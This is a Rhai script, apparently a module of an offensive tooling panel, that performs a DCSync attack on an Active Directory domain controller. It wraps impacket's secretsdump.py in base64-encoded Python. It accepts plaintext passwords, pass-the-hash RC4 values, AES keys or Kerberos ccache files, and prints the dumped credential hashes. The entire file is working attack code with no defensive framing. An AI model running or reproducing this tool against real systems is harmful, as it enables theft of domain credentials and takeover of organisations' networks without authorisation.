// dcsync.rhai - DCSync via secretsdump.py. args: panel domain user secret dc [just_user] [dc_ip]
// just_user empty = full dump (-dc-ip always passed to pin the KDC).

let venv = "./data/ad_bridge";
let domain = args[1];
let user = args[2];
let secret = args[3];
let dc = args[4];
let just = "";
if args.len() > 5 { just = args[5]; }
let dcip = dc;
if args.len() > 6 && args[6] != "" { dcip = args[6]; }
if domain == "" || user == "" || secret == "" || dc == "" {
    return "ERROR usage: dcsync panel domain user secret dc [just_user] [dc_ip]";
}
let b64_venv = internal_base64_encode(venv);
let b64_domain = internal_base64_encode(domain);
let b64_user = internal_base64_encode(user);
let b64_secret = internal_base64_encode(secret);
let b64_dc = internal_base64_encode(dc);
let b64_just = internal_base64_encode(just);
let b64_dcip = internal_base64_encode(dcip);

let code = "import base64 as _b64\n" + "def _b64d(s):\n    return _b64.b64decode(s).decode()\n" + "import sys, os, glob, subprocess\nvenv, domain, user, secret, dc, just, dcip = " + "_b64d(\"" + b64_venv + "\")" + ", " + "_b64d(\"" + b64_domain + "\")" + ", " + "_b64d(\"" + b64_user + "\")" + ", " + "_b64d(\"" + b64_secret + "\")" + ", " + "_b64d(\"" + b64_dc + "\")" + ", " + "_b64d(\"" + b64_just + "\")" + ", " + "_b64d(\"" + b64_dcip + "\")" + "\nex = glob.glob(os.path.join(venv, 'bin', 'secretsdump.py'))\nif not ex:\n    print('DCSYNC_ERR secretsdump.py not found - run ad_bridge_setup'); sys.exit(0)\nauth = domain + '/' + user\ncmd = [sys.executable, ex[0], auth + '@' + dc, '-dc-ip', dcip]\nif secret.startswith('rc4:'):\n    cmd += ['-hashes', ':' + secret[4:]]\nelif secret.startswith('aes256:') or secret.startswith('aes128:'):\n    cmd += ['-aesKey', secret.split(':', 1)[1]]\nelif secret.startswith('ccache:'):\n    principal = secret.split(':', 1)[1]\n    os.environ['KRB5CCNAME'] = os.path.join(venv, principal + '.ccache')\n    cmd += ['-k', '-no-pass']\nelse:\n    pw = secret[3:] if secret.startswith('pw:') else secret\n    cmd[2] = auth + ':' + pw + '@' + dc\nif just != '':\n    cmd += ['-just-dc-user', just]\nr = subprocess.run(cmd, capture_output=True, text=True, timeout=240)\nout = (r.stdout or '')\nsecrets = [l for l in out.splitlines() if ':::' in l]\nif secrets:\n    print('DCSYNC_OK secrets=' + str(len(secrets)))\n    print('\\n'.join(secrets[:40]))\nelse:\n    tail = (r.stderr or '').strip().splitlines()\n    print('DCSYNC_ERR ' + (tail[-1] if tail else 'no output')[:300])\n";
return internal_python_in_venv(venv, code);
